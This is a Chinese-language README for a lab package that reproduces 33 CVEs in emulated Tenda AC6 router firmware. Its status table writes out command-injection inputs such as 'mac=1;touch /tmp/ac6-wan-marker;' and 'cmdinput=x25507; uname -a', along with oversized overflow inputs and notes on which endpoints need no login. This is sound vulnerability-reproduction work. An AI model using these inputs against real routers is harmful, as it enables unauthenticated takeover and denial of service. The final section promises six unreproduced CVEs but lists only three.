# Tenda AC6 V15.03.05.16 —— 固件仿真环境与 CVE-2026-153349 复现

固件：`US_AC6V1.0BR_V15.03.05.16_multi_TD01.rar` →
`US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin`
（sha256 `3c0168ba8ab89397314f59ae3fc108e25e30d941f7b93c83392e204280c7a8fc`）

本目录是一个**交付包**：只保留 POC、证据（PCAP）、报告与清单；
Docker 构建材料、解包中间件、脚本等在兄弟目录 `../tenda_ac6_15.03.05.16_build/` 里（可找回）。

## 目录

| 路径 | 内容 |
|---|---|
| `MANIFEST.json` | 交付契约（schema=1）：镜像/版本/每条 CVE 的结论与证据 sha256 |
| `poc/cve-2026-153349.py` | 独立可跑 PoC，末行 `REPRO_VERDICT: ...` |
| `evidence/CVE-2026-153349.pcap` | 真实 dumpcap 抓包（120 帧） |
| `evidence/SHA256SUMS` | pcap 校验和（`sha256sum -c` 可验） |
| `evidence/MAP.tsv` | 抓包溯源（iface / filter / 起止时间 / 帧数 / sha256） |
| `REPORT-CVE-2026-153349.md` | 复现报告（结论、调用链、仿真边界、没做的部分） |

## 当前结论一览

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-153349 | PASS | 120 | evidence/CVE-2026-153349.pcap | poc/cve-2026-153349.py | REPORT-CVE-2026-153349.md | unauthenticated POST /goform/fast_setting_internet_set with mac='1;touch /tmp/ac6-wan-marker;' -> httpd -> cfm SetValue wan1.macaddr -> netctrl op dispatch -> cfm Post multiWAN MacChange1 -> multiWAN 'ifconfig vlan2 hw ether 1;touch /tmp/ac6-wan-marker;' -> /bin/sh executed `touch` and created /fw/tmp/ac6-wan-marker |
| CVE-2026-154139 | PASS | 82 | evidence/CVE-2026-154139.pcap | poc/cve-2026-154139.py | REPORT-CVE-2026-154139.md | unauthenticated GET /goform/ate (no cookie) starts the ATE UDP service on port 7329; datagram 'wlctrl set ;touch /tmp/ac6-ate-marker;' -> atoi/split ';' -> doSystemCmd -> /bin/sh executed `touch` and created /fw/tmp/ac6-ate-marker (benign control datagram did not) |
| CVE-2025-29121 | PASS | 246 | evidence/CVE-2025-29121.pcap | poc/cve-2025-29121.py | REPORT-CVE-2025-29121.md | unauthenticated POST /goform/fast_setting_wifi_set with timeZone=A*600 overflows a stack buffer in form_fast_setting_wifi_set and crashes the vendor httpd (SIGSEGV, qemu 'uncaught target signal 11'; with -strace: si_addr=0x41414140 = the 'A' pattern); normal timeZone=UTC-8 -> HTTP 200, alive |
| CVE-2025-25505 | PASS | 168 | evidence/CVE-2025-25505.pcap | poc/cve-2025-25505.py | REPORT-CVE-2025-25505.md | unauthenticated GET /goform/getRebootStatus?callback=A*600 overflows a stack buffer in sub_452A4 and crashes the vendor httpd (SIGSEGV, qemu 'uncaught target signal 11'); short callback=hello -> HTTP 200 JSONP, alive |
| CVE-2025-50260 | PASS | 123 | evidence/CVE-2025-50260.pcap | poc/cve-2025-50260.py | REPORT-CVE-2025-50260.md | authenticated POST /goform/SetFirewallCfg with oversized firewallEn causes stack overflow in the vendor httpd; control with benign firewallEn -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-5854 | PASS | 118 | evidence/CVE-2025-5854.pcap | poc/cve-2025-5854.py | REPORT-CVE-2025-5854.md | authenticated POST /goform/AdvSetLanip with oversized lanMask causes stack overflow in the vendor httpd; control with benign lanMask -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2023-40847 | PASS | 118 | evidence/CVE-2023-40847.pcap | poc/cve-2023-40847.py | REPORT-CVE-2023-40847.md | authenticated POST /goform/AdvSetLanip with oversized lanMask causes stack overflow in the vendor httpd; control with benign lanMask -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-5852 | PASS | 119 | evidence/CVE-2025-5852.pcap | poc/cve-2025-5852.py | REPORT-CVE-2025-5852.md | authenticated POST /goform/setPptpUserList with oversized list causes stack overflow in the vendor httpd; control with benign list -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-50263 | PASS | 119 | evidence/CVE-2025-50263.pcap | poc/cve-2025-50263.py | REPORT-CVE-2025-50263.md | authenticated POST /goform/SetStaticRouteCfg with oversized list causes stack overflow in the vendor httpd; control with benign list -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2026-4961 | PASS | 130 | evidence/CVE-2026-4961.pcap | poc/cve-2026-4961.py | REPORT-CVE-2026-4961.md | authenticated POST /goform/QuickIndex with oversized PPPOEPassword causes stack overflow in the vendor httpd; control with benign PPPOEPassword -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-29030 | PASS | 123 | evidence/CVE-2025-29030.pcap | poc/cve-2025-29030.py | REPORT-CVE-2025-29030.md | authenticated POST /goform/WifiWpsOOB with oversized index causes stack overflow in the vendor httpd; control with benign index -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-29031 | PASS | 131 | evidence/CVE-2025-29031.pcap | poc/cve-2025-29031.py | REPORT-CVE-2025-29031.md | authenticated POST /goform/addressNat with oversized entrys causes stack overflow in the vendor httpd; control with benign entrys -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-52221 | PASS | 118 | evidence/CVE-2025-52221.pcap | poc/cve-2025-52221.py | REPORT-CVE-2025-52221.md | authenticated POST /goform/setcfm with oversized funcpara1 causes stack overflow in the vendor httpd; control with benign funcpara1 -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-50641 | PASS | 123 | evidence/CVE-2025-50641.pcap | poc/cve-2025-50641.py | REPORT-CVE-2025-50641.md | authenticated POST /goform/addWifiMacFilter with oversized deviceId causes stack overflow in the vendor httpd; control with benign deviceId -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-50258 | PASS | 123 | evidence/CVE-2025-50258.pcap | poc/cve-2025-50258.py | REPORT-CVE-2025-50258.md | authenticated POST /goform/SetSysTimeCfg with oversized time causes stack overflow in the vendor httpd; control with benign time -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-44172 | PASS | 115 | evidence/CVE-2025-44172.pcap | poc/cve-2025-44172.py | REPORT-CVE-2025-44172.md | authenticated POST /goform/PowerSaveSet with oversized time causes stack overflow in the vendor httpd; control with benign time -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2023-40844 | PASS | 115 | evidence/CVE-2023-40844.pcap | poc/cve-2023-40844.py | REPORT-CVE-2023-40844.md | authenticated POST /goform/WifiBasicSet with oversized security causes stack overflow in the vendor httpd; control with benign security -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-29029 | PASS | 119 | evidence/CVE-2025-29029.pcap | poc/cve-2025-29029.py | REPORT-CVE-2025-29029.md | authenticated POST /goform/SetSpeedWan with oversized speed_dir causes stack overflow in the vendor httpd; control with benign speed_dir -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-25343 | PASS | 117 | evidence/CVE-2025-25343.pcap | poc/cve-2025-25343.py | REPORT-CVE-2025-25343.md | authenticated GET /goform/exeCommand with oversized cmdinput causes stack overflow in the vendor httpd; control with benign cmdinput -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-57528 | PASS | 117 | evidence/CVE-2025-57528.pcap | poc/cve-2025-57528.py | REPORT-CVE-2025-57528.md | authenticated POST /goform/setcfm with oversized funcpara1 causes stack overflow in the vendor httpd; control with benign funcpara1 -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2026-4960 | PASS | 121 | evidence/CVE-2026-4960.pcap | poc/cve-2026-4960.py | REPORT-CVE-2026-4960.md | authenticated POST /goform/WizardHandle with oversized PPW causes stack overflow in the vendor httpd; control with benign PPW -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-25507 | PASS | 85 | evidence/CVE-2025-25507.pcap | poc/cve-2025-25507.py | REPORT-CVE-2025-25507.md | authenticated GET /goform/exeCommand?cmdinput='x25507; uname -a' is executed by doSystemCmd and its output is echoed back; unauthenticated control got no execution; response/cmdTmp.txt contains: Linux 7394a07b4c8c 6.19.14+kali-amd64 #1 SMP PREEMPT_DYNAMIC Kali 6.19.14-1+kali1 (2026-05-05) armv7l GNU/Linux |
| CVE-2023-40837 | PASS | 75 | evidence/CVE-2023-40837.pcap | poc/cve-2023-40837.py | REPORT-CVE-2023-40837.md | authenticated POST /goform/SetIPTVCfg stbEn=1 list='"; uname -a > /tmp/cve40837.out; echo "' is passed unfiltered to doSystemCmd("nvram set adv.iptv.stballvlans=\"%s\"") in sub_ADD50 (formSetIptv); the injected `uname -a` ran and its output is in /tmp/cve40837.out inside the firmware: Linux ee2f1c943ec0 6.19.14+kali-amd64 #1 SMP PREEMPT_DYNAMIC Kali 6.19.14-1+kali1 (2026-05-05) armv7l GNU/Linux |
| CVE-2023-40839 | PASS | 75 | evidence/CVE-2023-40839.pcap | poc/cve-2023-40839.py | REPORT-CVE-2023-40839.md | authenticated POST /goform/SetIPTVCfg stbEn=0 list='"; uname -a > /tmp/cve40839.out; echo "' is passed unfiltered to doSystemCmd("nvram set adv.iptv.stballvlans=\"%s\"") in sub_ADF3C (formSetIptv); the injected `uname -a` ran and its output is in /tmp/cve40839.out inside the firmware: Linux 6b9d75c0b029 6.19.14+kali-amd64 #1 SMP PREEMPT_DYNAMIC Kali 6.19.14-1+kali1 (2026-05-05) armv7l GNU/Linux |
| CVE-2025-46035 | PASS | 117 | evidence/CVE-2025-46035.pcap | poc/cve-2025-46035.py | REPORT-CVE-2025-46035.md | authenticated GET /goform/openSchedWifi with oversized schedStartTime causes stack overflow in the vendor httpd; control with benign schedStartTime -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-0349 | PASS | 119 | evidence/CVE-2025-0349.pcap | poc/cve-2025-0349.py | REPORT-CVE-2025-0349.md | authenticated GET /goform/GetParentControlInfo with oversized mac causes stack overflow in the vendor httpd; control with benign mac -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2023-40842 | PASS | 62 | evidence/CVE-2023-40842.pcap | poc/cve-2023-40842.py | REPORT-CVE-2023-40842.md | unauthenticated GET /goform/SetFirewallCfg with Cookie 'password=<600 bytes>' overflows the 0x80-byte stack buffer in R7WebsSecurityHandler via unbounded sscanf(...,"%*[^=]=%[^;];*"); control with 40-byte cookie -> HTTP 302 and no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-1814 | PASS | 118 | evidence/CVE-2025-1814.pcap | poc/cve-2025-1814.py | REPORT-CVE-2025-1814.md | authenticated POST /goform/WifiExtraSet with oversized wpapsk_crypto causes stack overflow in the vendor httpd; control with benign wpapsk_crypto -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2023-40840 | PASS | 124 | evidence/CVE-2023-40840.pcap | poc/cve-2023-40840.py | REPORT-CVE-2023-40840.md | authenticated GET /goform/WifiExtraGet with nvram wl2g.extra.wpapsk_crypto=1000*'A' (lab CFM SetValue fixture) causes stack overflow in fromGetWirelessRepeat; control with 'aes' -> HTTP 200 and no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2023-40838 | PASS | 124 | evidence/CVE-2023-40838.pcap | poc/cve-2023-40838.py | REPORT-CVE-2023-40838.md | authenticated POST /goform/setcfm funcname=LoadDhcpService with nvram lan.gst.1.ip=200*'A' (lab CFM SetValue fixture) causes stack overflow in sub_3A1D0; control with 192.168.2.1 -> handler answers and no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2023-40843 | PASS | 118 | evidence/CVE-2023-40843.pcap | poc/cve-2023-40843.py | REPORT-CVE-2023-40843.md | authenticated POST /goform/AdvSetMacMtuWan with oversized wanMTU causes stack overflow in the vendor httpd; control with benign wanMTU -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2025-50262 | PASS | 119 | evidence/CVE-2025-50262.pcap | poc/cve-2025-50262.py | REPORT-CVE-2025-50262.md | authenticated POST /goform/SetNetControlList with oversized list causes stack overflow in the vendor httpd; control with benign list -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |
| CVE-2023-40848 | PASS | 119 | evidence/CVE-2023-40848.pcap | poc/cve-2023-40848.py | REPORT-CVE-2023-40848.md | authenticated POST /goform/SetNetControlList with oversized list causes stack overflow in the vendor httpd; control with benign list -> no SIGSEGV, trigger -> httpd dead + qemu log 'uncaught target signal 11' (lines 0->1) |

总计 33 条：PASS=33 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 环境（Docker 镜像）

- 基础：debian:trixie + `qemu-user-static` + 从 SquashFS 解包的厂商 rootfs
  （`qemu-arm-static` + chroot 跑**厂商原版** ARM/uClibc 二进制）
- 镜像：`tenda-ac6:15.03.05.16`，digest
  `sha256:1fa874b9b7411f75ed7819dbce29b7ca8778b0862495a1c7c09616a2ca9e2d5f`
- 导出 tar：`/home/kali/tenda-ac6-15.03.05.16.tar`，sha256 `f6427b6f96ae96ae8da4981d5de4647216c69b15e7e08d4e44c0d98cf2fc4c78`
- 容器内监听：`172.17.0.16:80`（`webs: Listening for HTTP requests at address …`）
- 守护进程：entrypoint 拉起 `cfmd` 桩（Python）→ `httpd` → `netctrl` → `multiWAN`

### 导入与启动

```bash
docker load -i /home/kali/tenda-ac6-15.03.05.16.tar
docker run -d --name ac6lab tenda-ac6:15.03.05.16
# 等 httpd 起来（entrypoint 打印 "httpd listening on TCP 80"）
docker logs ac6lab
IP=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' ac6lab)
curl --noproxy '*' -sS -o /dev/null -w '%{http_code}\n' "http://$IP/"

# 等 netctrl / multiWAN 初始化完成（约 110 s）
timeout 200 bash -c "until docker exec ac6lab grep -q fast.seting.red /var/log/cfmd_stub.log 2>/dev/null; do sleep 1; done"
```

注意：访问宿主机/容器端口要 `--noproxy '*'`（宿主有全局代理）。

### 镜像里做了什么（lab 仿真件，原文件保留在镜像 `/lab/`）

1. `lib/libChipApi.so`：`get_eth_name(0)`（= LAN 网口名）返回的字符串 `br0` → `eth0`
   （4 字节字面量 0x29d0）。容器里唯一接口是 `eth0`。
2. `lib/libCfm.so`：`bcm_nvram_get()` 去掉 `read()==4` 硬判、偏移置 0（2 条指令），
   并建 1 字节 `/dev/nvram`，避免无 nvram 设备时 httpd 空指针崩溃。
3. **cfmd Python 桩**（`/cfmd_stub.py`）：实现 `libCfm.so` 的 2016 字节 CFM socket 协议
   （GetValue/SetValue/UnSetValue/CommitCfm/GetSwitchport），把配置值存在内存里；
   初值取自固件自带 `nvram_default.cfg` / `default.cfg`。
   （厂商 `cfmd` 本身在 qemu-user 下 SIGSEGV，跑不起来。）
4. **clone shim**（`/lib/qemu_thread_shim.so`，ARM，3 条指令，源码 `/lab/qemu_thread_shim.S`）：
   uClibc 0.9.32 linuxthreads 的 `pthread_create` 传的 clone flags 不满足 qemu-user 的
   CLONE_THREAD 要求（EINVAL）；shim 在 `CLONE_VM` 时补 `CLONE_THREAD|CLONE_SYSVSEM`。
   经 `qemu-arm-static -E LD_PRELOAD=...` 注入，厂商二进制不改。
5. `/dev/gsbmac`、`/dev/fence` 空普通文件：`libtpi` 初始化时反复 open 这两个厂商内核设备，
   没有节点就卡在重试循环里。
6. `netctrl`/`multiWAN` 用 `( ... & wait ) &` 包一层启动：linuxthreads 的 manager 线程
   在 `getppid()==1` 时会把全部线程 SIGKILL。

**镜像重建记录（第六轮，2026-12-17）**：为复现 CVE-2025-50262 / CVE-2023-40848 的
`formSetQosBand` → `sub_7D858` 栈溢出，补全了 cfmd 桩对 CFM type 0x11（`UnSetValue`）
的应答（→ type 0x12 + name），据此重建镜像 `tenda-ac6:15.03.05.16`
（digest `sha256:1fa874b9b7411f75ed7819dbce29b7ca8778b0862495a1c7c09616a2ca9e2d5f`）。
**镜像内厂商二进制与旧镜像逐字节一致**（`/fw/bin` `/fw/sbin` `/fw/lib` `/fw/usr/lib`
共 142 个文件 sha256 全部相同），改动只在 cfmd 桩。此前 31 条 pcap 是在旧镜像
（digest `sha256:abb830ca3b27c55b8c3a6e6827b3b32c850947d27bca737d057d7ff442689572`）
上抓的，漏洞 handler 未变；新增 2 条 PASS 的 pcap 用新镜像抓取。

**没有仿真**：内核模块、wifi/交换芯片 ioctl、`/proc/mtd` flash、真 `/dev/nvram`、
厂商 `cfmd` 二进制。详见报告 §3.2–3.3。

## 复现 CVE-2026-153349

```bash
# 抓包（宿主机 dumpcap；容器流量在 docker0 上可见）
/home/kali/ai/vul/kit/scripts/capture-pcap.sh start ac6cve \
    --iface docker0 --filter "host $IP and tcp port 80" --max-secs 300

# 跑 PoC（默认容器名 ac6run，可用 --container ac6lab 改）
python3 poc/cve-2026-153349.py --target http://$IP --container ac6lab

/home/kali/ai/vul/kit/scripts/capture-pcap.sh stop ac6cve --summary
/home/kali/ai/vul/kit/scripts/capture-pcap.sh archive ac6cve evidence/CVE-2026-153349.pcap --force

/home/kali/ai/vul/kit/scripts/repro-verify.sh poc/cve-2026-153349.py --target http://$IP \
    --cve CVE-2026-153349 --project "$(pwd)" --update-manifest --timeout 400
docker rm -f ac6lab
```

**结论：`REPRO_VERIFY: PASS`。**
无 Cookie 的 `POST /goform/fast_setting_internet_set`
（`netWanType=0&cloneType=2&mac=1;touch /tmp/ac6-wan-marker;`）经过
httpd → libCfm → cfm CLI → netctrl → multiWAN 链，最终由 multiWAN 的
`ifconfig vlan2 hw ether <mac>` 拼接进 `/bin/sh -c`，注入的 `touch` 在约 12 s 后
创建了容器内 `/fw/tmp/ac6-wan-marker`；对照组（合法 mac）不产生 marker。
详见 `REPORT-CVE-2026-153349.md`。

## NVD “AC6” 搜索命中与筛选（2026-12-17）

- 页面：`https://nvd.nist.gov/vuln/search?sortOrder=5&sortDirection=1&keyword=AC6&resultType=records`
  （NVD 前端是 SPA，页面本身取不到结果列表；改用官方 API 2.0 按同一关键词取：
  `GET https://services.nvd.nist.gov/rest/json/cves/2.0?keywordSearch=AC6&resultsPerPage=2000`）
- 命中 **158** 条：Tenda AC6 + 固件 15.03.05.16 相关 **39** 条；
  Tenda AC6 其它版本（15.03.05.19 / 15.03.06.50 / AC6V2 等）78 条；
  Tenda 其它型号 23 条；非 Tenda（华为 AC6005/AC6605、Trango 等）18 条。

### 非 Tenda（18 条，不相关）

- 华为 AC6005/AC6605/AC6003/ACU2 等 WLAN 接入控制器、Trango Altum AC600、以及其它厂商产品名里带 "AC6" 的条目——不是 Tenda AC6 路由器，**不适用**。

### Tenda AC6 其它版本（78 条）/ Tenda 其它型号（23 条）

- 版本不是 15.03.05.16（如 AC6 15.03.05.19、AC6V2 ≤15.03.06.50、AC9/AC10/AC15/AC18 等），**不在本环境固件范围**；未尝试。

### Tenda AC6 + 15.03.05.16（39 条）

| CVE | 类型 / 端点 | 本轮处置 |
|---|---|---|
| CVE-2023-39670 | Tenda AC6 _US_AC6V1.0BR_V15.03.05.16 was discovered to contain a buffer overflow via the function fgets. | 未定位（原报告已删；44 个 fgets 调用点静态审查未见可触发错配） |
| CVE-2023-40846 | Tenda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin is vulnerable to Buffer Overflow via function sub_90998. | 未复现（有代码路径但输入不可控） |
| CVE-2023-40837 | Tenda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin function 'sub_ADD50' contains a command execution vulnerability. In t | PASS（见 STATUS 表 / `REPORT-CVE-2023-40837.md`） |
| CVE-2023-40838 | Tenda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin function 'sub_3A1D0' contains a command execution vulnerability. | PASS（见 STATUS 表 / `REPORT-CVE-2023-40838.md`） |
| CVE-2023-40839 | Tenda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin function 'sub_ADF3C' contains a command execution vulnerability. In t | PASS（见 STATUS 表 / `REPORT-CVE-2023-40839.md`） |
| CVE-2023-40840 | Tenda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin is vulnerable to Buffer Overflow via function "fromGetWirelessRepeat. | PASS（见 STATUS 表 / `REPORT-CVE-2023-40840.md`） |
| CVE-2023-40841 | Tenda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin is vulnerable to Buffer Overflow via function "add_white_node," | 不可复现 |
| CVE-2023-40842 | Tengda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin is vulnerable to Buffer Overflow via function "R7WebsSecurityHandler | PASS（见 STATUS 表 / `REPORT-CVE-2023-40842.md`） |
| CVE-2023-40843 | Tenda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin is vulnerable to Buffer Overflow via function "sub_73004." | PASS（见 STATUS 表 / `REPORT-CVE-2023-40843.md`） |
| CVE-2023-40844 | Tenda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin is vulnerable to Buffer Overflow via function 'formWifiBasicSet.' | PASS（见 STATUS 表 / `REPORT-CVE-2023-40844.md`） |
| CVE-2023-40845 | Tenda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin is vulnerable to Buffer Overflow via function 'sub_34FD0.' In the fun | 未定位到入口（本 build 不可达） |
| CVE-2023-40847 | Tenda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin is vulnerable to Buffer Overflow via the function "initIpAddrInfo." I | PASS（见 STATUS 表 / `REPORT-CVE-2023-40847.md`） |
| CVE-2023-40848 | Tenda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01.bin is vulnerable to Buffer Overflow via the function "sub_7D858." | PASS（见 STATUS 表 / `REPORT-CVE-2023-40848.md`） |
| CVE-2025-0349 | A vulnerability classified as critical has been found in Tenda AC6 15.03.05.16. Affected is the function GetParentContro | PASS（见 STATUS 表 / `REPORT-CVE-2025-0349.md`） |
| CVE-2025-25343 | Tenda AC6 V15.03.05.16 firmware has a buffer overflow vulnerability in the formexeCommand function. | PASS（见 STATUS 表 / `REPORT-CVE-2025-25343.md`） |
| CVE-2025-25505 | Tenda AC6 15.03.05.16_multi is vulnerable to Buffer Overflow in the sub_452A4 function. | PASS（见 STATUS 表 / `REPORT-CVE-2025-25505.md`） |
| CVE-2025-25507 | There is a RCE vulnerability in Tenda AC6 15.03.05.16_multi. In the formexeCommand function, the parameter cmdinput will | PASS（见 STATUS 表 / `REPORT-CVE-2025-25507.md`） |
| CVE-2025-1814 | A vulnerability, which was classified as critical, has been found in Tenda AC6 15.03.05.16. Affected by this issue is so | PASS（见 STATUS 表 / `REPORT-CVE-2025-1814.md`） |
| CVE-2025-29029 | Tenda AC6 v15.03.05.16 was discovered to contain a buffer overflow via the formSetSpeedWan function. | PASS（见 STATUS 表 / `REPORT-CVE-2025-29029.md`） |
| CVE-2025-29030 | Tenda AC6 v15.03.05.16 was discovered to contain a buffer overflow via the formWifiWpsOOB function. | PASS（见 STATUS 表 / `REPORT-CVE-2025-29030.md`） |
| CVE-2025-29031 | Tenda AC6 v15.03.05.16 was discovered to contain a buffer overflow via the fromAddressNat function. | PASS（见 STATUS 表 / `REPORT-CVE-2025-29031.md`） |
| CVE-2025-29121 | A vulnerability was found in Tenda AC6 V15.03.05.16. The vulnerability affects the functionality of the /goform/fast_set | PASS（见 STATUS 表 / `REPORT-CVE-2025-29121.md`） |
| CVE-2025-44172 | Tenda AC6 V15.03.05.16 was discovered to contain a stack overflow via the time parameter in the setSmartPowerManagement  | PASS（见 STATUS 表 / `REPORT-CVE-2025-44172.md`） |
| CVE-2025-5852 | A vulnerability classified as critical has been found in Tenda AC6 15.03.05.16. Affected is the function formSetPPTPUser | PASS（见 STATUS 表 / `REPORT-CVE-2025-5852.md`） |
| CVE-2025-5853 | A vulnerability classified as critical was found in Tenda AC6 15.03.05.16. Affected by this vulnerability is the functio | 不可复现 |
| CVE-2025-5854 | A vulnerability, which was classified as critical, has been found in Tenda AC6 15.03.05.16. Affected by this issue is th | PASS（见 STATUS 表 / `REPORT-CVE-2025-5854.md`） |
| CVE-2025-5855 | A vulnerability, which was classified as critical, was found in Tenda AC6 15.03.05.16. This affects the function formSet | 不可复现 |
| CVE-2025-46035 | Buffer Overflow vulnerability in Tenda AC6 v.15.03.05.16 allows a remote attacker to cause a denial of service via the o | PASS（见 STATUS 表 / `REPORT-CVE-2025-46035.md`） |
| CVE-2025-50641 | Tenda AC6 15.03.05.16_multi is vulnerable to Buffer Overflow in the addWifiMacFilter function via the parameter deviceId | PASS（见 STATUS 表 / `REPORT-CVE-2025-50641.md`） |
| CVE-2025-50258 | Tenda AC6 v15.03.05.16_multi is vulnerable to Buffer Overflow in the SetSysTimeCfg function via the time parameter. | PASS（见 STATUS 表 / `REPORT-CVE-2025-50258.md`） |
| CVE-2025-50260 | Tenda AC6 v15.03.05.16_multi is vulnerable to Buffer Overflow in the formSetFirewallCfg function via the firewallEn para | PASS（见 STATUS 表 / `REPORT-CVE-2025-50260.md`） |
| CVE-2025-50262 | Tenda AC6 v15.03.05.16_multi is vulnerable to Buffer Overflow in the formSetQosBand function via the list parameter. | PASS（见 STATUS 表 / `REPORT-CVE-2025-50262.md`） |
| CVE-2025-50263 | Tenda AC6 v15.03.05.16_multi is vulnerable to Buffer Overflow in the fromSetRouteStatic function via the list parameter. | PASS（见 STATUS 表 / `REPORT-CVE-2025-50263.md`） |
| CVE-2025-57528 | An issue was discovered in Tenda AC6 US_AC6V1.0BR_V15.03.05.16_multi_TD01 allowing attackers to cause a denial of servic | PASS（见 STATUS 表 / `REPORT-CVE-2025-57528.md`） |
| CVE-2026-4960 | A vulnerability was determined in Tenda AC6 15.03.05.16. Affected is the function fromWizardHandle of the file /goform/W | PASS（见 STATUS 表 / `REPORT-CVE-2026-4960.md`） |
| CVE-2026-4961 | A vulnerability was identified in Tenda AC6 15.03.05.16. Affected by this vulnerability is the function formQuickIndex o | PASS（见 STATUS 表 / `REPORT-CVE-2026-4961.md`） |
| CVE-2025-52221 | Tenda AC6 15.03.05.16_multi is vulnerable to Buffer Overflow in the formSetCfm function via the funcname, funcpara1, and | PASS（见 STATUS 表 / `REPORT-CVE-2025-52221.md`） |
| CVE-2026-153349 | A security vulnerability has been detected in Tenda AC6 15.03.05.16. Affected by this issue is some unknown functionalit | PASS（见 STATUS 表 / `REPORT-CVE-2026-153349.md`） |
| CVE-2026-154139 | A vulnerability was identified in Tenda AC6 15.03.05.16. The impacted element is the function R7WebsSecurityHandler of t | PASS（见 STATUS 表 / `REPORT-CVE-2026-154139.md`） |

可达性实测（无 Cookie GET）：`/goform/ate`、`/goform/getRebootStatus` 放行（无认证前缀表）；
`/goform/fast_setting*` 命中前缀放行；其余 26 个相关 `/goform/*` 端点（GetParentControlInfo、
WifiExtraSet、setPptpUserList、SetRemoteWebCfg、AdvSetLanip、SetRebootTimer、openSchedWifi、
addWifiMacFilter、SetSysTimeCfg、SetFirewallCfg、SetNetControlList、SetStaticRouteCfg、SetCfm、
WizardHandle、QuickIndex、formSetSpeedWan、WifiWpsOOB、fromAddressNat、setSmartPowerManagement、
getRootStatus、exeCommand、setIptv、WifiBasicSet、GetIPTVCfg）无 Cookie 时一律 302 重定向到登录页。
（以上为第一轮的未认证可达性记录。）

后续轮次已打通认证链（`/goform/fast_setting_wifi_set` 白名单 → `sys.userpass`+`ali.reset.cfg=0`
→ `/login/Auth` 拿 `Set-Cookie`），把上述 39 条里能复现的逐条做完：**33 条 PASS**（见 STATUS 表），
余 6 条未 PASS（不可复现 / 输入不可控 / 本 build 不可达 / 未定位），依据见下一节。

### 未 PASS 的 6 条及依据（第六轮复核）

其余 33 条为 PASS（见下方 STATUS 表）。下面 6 条**没有** PASS 记录，依据如下（静态 + 已有动态实测）：

| CVE | 结论 | 依据（要点） |
|---|---|---|
| CVE-2023-40841 | 不可复现（校验在位） | add_white_node 仅 `strcpy(fp-0x128[0x100], domain)` 一处，前置 `strlen(domain)<=0xff`（0x8c5ac）；实测 255×A → errCode 0 不崩、256×A → errCode 1 被拦；tpi(type=3) memcpy ≤0x127 安全；无其它 whitelist 入口。 |
| CVE-2025-5853 | 不可复现（参数有界） | formSetSafeWanWebMan → `0xb3214(remoteIp, "255.255.255.255", 4)` → initIpAddrInfo：ip 侧 `strncpy(...,0x1f)`（0xb0d24）有界；会无界 strcpy 的是 mask（0xb0d94），此处 mask 是固定字面量。动态 remoteIp=2000×A → 200，不崩。 |
| CVE-2025-5855 | 不可复现（无溢出点） | formSetRebootTimer：`sscanf("%d:%d")` + `sprintf("%d%d:%d")` 全是 int，输出 ≤33B 写入 fp-0x40；动态 2000×A 不崩。 |
